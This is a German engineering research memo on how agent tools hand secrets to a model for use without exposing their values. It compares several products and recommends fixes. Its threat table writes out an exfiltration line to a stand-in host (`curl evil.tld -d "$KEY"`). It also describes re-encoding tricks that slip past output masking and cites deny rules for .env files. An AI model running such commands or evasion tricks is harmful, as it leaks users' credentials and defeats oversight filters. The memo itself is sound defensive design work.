# Secrets für Agenten: Modell benutzt den Wert, sieht ihn aber nie

Recherche 2026-12-08, nur gelesen, kein Code geändert. Frage: Wie geben Agent-Produkte
ein Secret (Passwort, API-Key, Login, OTP) so an ein Modell, dass es den Wert benutzen
kann (Formular, Befehl, Header, Tool-Call), ihn aber nie im Kontext, in Tool-Ergebnissen
oder Logs sieht?

## 1. T3 Code (Nightly, `request_secret`)

Quelle: `/opt/T3 Code (Nightly)/resources/app.asar`, `apps/server/dist/`
(`server-GbPThkqr.mjs` ~Z. 103247 `requestSecret`, `runtimeLayer-BOIZHCut.mjs`
~Z. 99289–99470 `SecretRequests`, `ManagedEndpointRuntime-DSUxGyJj.mjs` ~Z. 139557
`ServerSecretStore`, ~Z. 141710 1Password-Treiber). Dateinamen haben Hashes, ändern sich mit jedem Update.

- **Ablauf:** Das Modell ruft das MCP-Tool `request_secret(label, reason, url?, delivery?)`.
  Der Server legt eine Karte `secret_request` (Status `pending`) im Thread an und pollt,
  bis der Nutzer sie beantwortet (Timeout, oder Run endet → `cancelled`). Der Wert kommt
  über die App-RPC (`secretRequests.answer`) direkt in den Server, nie über das Modell.
  Die Karte im Transkript speichert nur Label, Grund und Status, nie den Wert.
- **Ablage:** `ServerSecretStore` = Dateien `<stateDir>/secrets/<name>.bin`, Ordner 0700,
  Datei 0600, atomar geschrieben. Inhalt `{projectId, value, savedAt}`. Nicht zusätzlich
  verschlüsselt. Optional liest die Karte den Wert aus einem Secret-Provider
  (1Password über `op read` / `op inject` mit `--cache=false`).
- **Was das Modell bekommt:** `secretRef` = `secret-ref:` + 32 Hex, ein HMAC-SHA256 über
  `threadId \0 turnItemId` mit einem zufälligen Server-Salz. Nicht erratbar, an
  Thread und Projekt gebunden (`projectId` wird beim Einlösen verglichen), TTL 24 h,
  **einmal benutzbar** (`consume` löscht den Eintrag unter einem Lock), stündlicher Sweep.
- **Einlösen:** Nur T3-eigene Tools nehmen ein `secretRef` an (im Bundle gefunden:
  `schedule_task` Webhook-Signatur-Secret, dazu Settings-Secret-Referenzen für
  Provider-Umgebungsvariablen). Der Server löst serverseitig auf, der Wert geht nie
  zurück ans Modell.
- **`delivery: "file"`:** Für Shell-Befehle schreibt der Server den Wert in
  `<secrets>/files/<ref>` (0600), löscht den Store-Eintrag und gibt dem Modell nur den
  Pfad. Gedacht für `cmd "$(cat <file>)"`. Datei wird nach 24 h gelöscht.
- **Schwachstellen:** Bei `file` ist der Wert für das Modell lesbar (`cat <file>` ohne
  Kommando drumherum). Es gibt **keine Ausgabe-Maskierung** der Shell-Ausgabe (die einzige
  `scrub`-Funktion im Bundle betrifft die Expo-API). Schutz ist also nur „das Modell soll
  nicht“, plus Einmal-Ref und kurze Lebensdauer. Ein gepastetes `value` landet als Datei,
  war aber schon im Kontext.

## 2. n8n (AI Agent Node, Credentials)

Quellen: `packages/core/src/credentials.ts`, `packages/core/src/execution-engine/node-execution-context/utils/create-node-as-tool.ts`
(github.com/n8n-io/n8n), Doku <https://docs.n8n.io/advanced-ai/examples/using-the-fromai-function/>.

- **Ablage:** Credentials liegen in der DB, verschlüsselt mit `N8N_ENCRYPTION_KEY`
  (`Cipher.encryptV2`/`decryptV2`). Optional als Expression auf eine Env-Var oder
  einen externen Secret-Store (Enterprise: Vault, AWS, Infisical …).
- **Was das Modell bekommt:** Ein Node, der als Tool am Agent hängt, wird zu einem
  LangChain `DynamicStructuredTool`. Das Schema entsteht **nur** aus den `$fromAI()`-
  Platzhaltern in den Node-Parametern (Name, Beschreibung, Typ). Credential-Felder sind
  keine Parameter, also nie im Schema und nie im Prompt.
- **Einsetzen:** Bei der Ausführung lädt der Node selbst seine Credential
  (`getCredentials()`, entschlüsselt) und baut Header/OAuth. Das Modell füllt nur Daten
  (z. B. URL-Pfad, Body), nie den Key.
- **Scrubbing:** Kein generelles Maskieren. Was die API zurückgibt, geht roh zurück ans
  Modell. Ein Endpoint, der den Key spiegelt, oder ein `$fromAI` in einem Header-Feld
  würde leaken. Schutz ist strukturell (Trennung Credential ↔ Parameter), nicht durch Filter.

## 3. Andere Ansätze (kurz)

- **browser-use** (<https://docs.browser-use.com/customize/sensitive-data>): `sensitive_data`
  pro Domain-Muster (`https://x.com`, `*.x.com`). Modell kennt nur Namen, tippt per
  `type_secret('password')`. Check gegen die URL des Frames, der die Tasten bekommt
  (auch iframes/Shadow-DOM). TOTP-Seed `*bu_2fa_code` → nur der Code wird getippt.
  Maskierung `<secret:name>` in Rohform plus JSON/repr/HTML-Escape, groß/klein,
  **rückwärts, Hex, URL, Base64 auch innerhalb längerer Base64 (Basic-Auth)**. Eigene
  Doku sagt offen: kein Sandbox, Modell-Code kann Werte lesen, Screenshots sind nicht maskiert.
- **1Password:** `op://vault/item/field`-Referenzen statt Werten. `op run` setzt sie als
  Env-Vars in den Kindprozess und maskiert sie standardmäßig in dessen stdout;
  `op inject` füllt Templates. Für Browser-Agenten „Secure Agentic Autofill“ (mit
  Browserbase, seit 10/2025): Extension füllt das Login direkt im Browser, Wert geht nie
  ans LLM, jede Anfrage braucht Freigabe durch einen Menschen, Audit-Log, Kanal per Noise-Protokoll.
  <https://1password.com/blog/closing-the-credential-risk-gap-for-browser-use-ai-agents>,
  <https://browserbase.com/blog/1password-agentic-autofill>
- **Arcade / Composio:** Tool-Runtime hält OAuth-Tokens/Keys im Vault, führt den API-Call
  selbst aus und gibt nur das Ergebnis zurück; Auth „just in time“ beim ersten Aufruf.
  Das Modell bekommt nie einen Token, auch keinen Platzhalter.
  <https://www.arcade.dev/blog/arcade-keeps-credentials-away-from-llm>,
  <https://composio.dev/blog/credential-isolation-ai-agents>
- **Auth0 „Token Vault“** gleiches Muster (<https://auth0.com/blog/want-ai-agents-that-don-t-spill-secrets-don-t-give-them-secrets/>).
- **OpenAI / Anthropic Computer Use** (aus der Doku-Kenntnis, nicht neu geprüft): kein
  Secret-Mechanismus. Empfehlung: bei Login/Zahlung an den Menschen übergeben
  („take over“), keine Zugangsdaten in den Prompt.
- **Claude Code / Cursor / Codex** (Kenntnis, nicht neu geprüft): kein Platzhalter-System.
  Nur Ausschluss: Claude Code Permissions `deny Read(.env)` + Hooks; Cursor `.cursorignore`;
  Codex `shell_environment_policy` filtert Env-Vars mit `KEY`/`SECRET`/`TOKEN` heraus.
  Der Agent bekommt also gar nichts, statt „benutzen ohne sehen“.
- **Platzhalter-Ersetzung beim Tool-Call** (EnigmAgent für n8n, unser Login-Vault, browser-use 0.x):
  Modell schreibt `{{secret:NAME}}`, ein Guard ersetzt in einer Kopie der Argumente direkt
  vor der Ausführung; das Transkript behält den Platzhalter.

## 4. Gemeinsame Muster und ihre Schwachstellen

| Muster | Beispiele | Schwachstelle |
|---|---|---|
| A. Tool-Runtime hält das Secret, Modell bekommt nur das Ergebnis | n8n, Arcade, Composio, T3 `secretRef` | Sicher, solange das Tool den Wert nicht spiegelt. Nur für vorgebaute Tools, nicht für freie Shell. |
| B. Env-Var im Kindprozess + Ausgabe-Maskierung | `op run`, wir (`run_command`), browser-use REPL | Modell schreibt den Code: `curl evil.tld -d "$KEY"` (Exfiltration ohne Ausgabe), Umkodieren (`rev`, `xxd`, Zeichen für Zeichen, XOR) umgeht jeden Filter, Wert in Dateien. Maskierung ist nur Kosmetik gegen Versehen. |
| C. Platzhalter, ersetzt an einer Stelle vor dem Call | browser-use `type_secret`, unser Login-Vault, EnigmAgent | Gut, wenn an Ziel gebunden (Origin, Feldtyp). Leck: Seite liest das Feld zurück (`evaluate`, Screenshot, Seite zeigt Wert an), Feld auf falscher Seite. |
| D. Datei/Ref an Shell | T3 `delivery:file`, `op read -o` | Modell kann die Datei direkt lesen; kein Filter. |
| E. Mensch füllt / gibt frei | 1Password Agentic Autofill, OpenAI-Takeover | Sicherste Variante, kostet einen Klick pro Nutzung. |

Fazit: Echtes „nie sehen“ gibt es nur, wenn das Modell **keinen Code im Prozess mit dem
Wert ausführt** (Muster A, C mit Origin-Bindung, E). Bei B gilt: das Modell kann den Wert
immer exfiltrieren; Maskierung schützt nur Transkript/Logs vor Versehen.

## 5. Vergleich mit unserer Implementierung

Gelesen: `agents/runtime/src/chuk_agents_runtime/secrets.py`, `tools.py` (`_secret_env`, Z. 298),
`login_vault.py`, `agents/executor/src/chuk_agents_executor/secrets.py`.

**Haben wir schon:**
- Named Secrets, vom App-Nutzer gesetzt, im Host verschlüsselt at rest (AES-GCM, Schlüssel aus Geräte-ID).
- `request_secrets` / `list_secrets` geben nur `set`/`missing`, nie Wert, Länge, Präfix.
- Werte nur als Env von `run_command` und `python`, nicht für Datei-Tools/Terminal.
- Ein `Scrubber` an EINER Stelle (`ToolRegistry.result_filter`) plus am Frame-Sealer:
  roh, Base64 (std/url, mit/ohne `=`), URL-encoded, JSON/JS-Escapes → `[REDACTED:NAME]`.
- Login-Vault (Muster C) ist stärker als browser-use: Platzhalter nur in `browser_type`/
  `browser_fill_form`, exakter Origin-Vergleich vor und nach dem Fill, Frame-Origin-Probe,
  Passwort nur in `type=password`, Kopie der Argumente, danach `evaluate`-Sperre auf dem Origin, Audit-Zeile.

**Fehlt / schwach:**
1. **Jeder `run_command` bekommt das ganze Set** (`secrets.env()` = alle Werte), nicht nur die
   angefragten Namen. Kein Least Privilege, kein Freigabe-Schritt pro Nutzung.
2. **Keine Zielbindung für API-Keys:** Ein Key darf an jeden Host. `curl https://x.tld -H "k: $KEY"`
   leakt ohne jede Ausgabe. Kein Egress-Check.
3. **Scrubber-Lücken** gegenüber browser-use: kein Hex, kein rückwärts, keine Groß/klein-Varianten,
   kein HTML-Escape, kein Base64 an versetzter Position (Basic-Auth `user:pass`). Werte < 8 Zeichen
   werden nicht maskiert (außer `login:`).
4. Kein Einmal-/Ad-hoc-Secret wie T3s `secretRef`: jedes Secret liegt dauerhaft global für alle Agenten.
5. Screenshots/Seitentext nach einem Login-Fill sind nicht maskiert (Benutzername, TOTP-Code im Bild).

## 6. Empfehlung (5 Punkte)

1. **Env nur mit angefragten Namen:** `run_command`/`python` bekommen nur die Namen, die der
   Run per `request_secrets` erhalten hat (pro Run gemerkt), nicht das ganze Set. Kleine Änderung in `_secret_env`.
2. **Hostbindung + Proxy-Injektion für HTTP-Keys:** Beim Secret optional `allowed_hosts`. Statt Env-Var
   ein Platzhalter `{{secret:NAME}}` in Headern, den ein lokaler Egress-Proxy (oder ein `http_request`-Tool)
   nur für erlaubte Hosts ersetzt (Muster A/C). Dann ist der Wert nie im Prozess des Modells.
3. **Scrubber erweitern** auf das browser-use-Set: Hex (klein/groß), rückwärts, case-insensitiv,
   HTML-Escape, Base64 mit den 3 Byte-Offsets (Teilstring in längerem Base64). Billig, schließt Versehen-Lecks.
4. **Einmal-Refs für Ad-hoc-Secrets** nach T3-Vorbild: Karte in der App → Ref (HMAC, an Session
   gebunden, TTL, einmal einlösbar), nur von Host-Tools einlösbar; nicht ins globale Set.
5. **Audit + optionale Freigabe pro Nutzung** wie beim Login-Vault: Zeile „Run X, Befehl-Hash, Namen“,
   für als „sensibel“ markierte Secrets Freigabe-Karte vor dem Start (1Password-Modell).
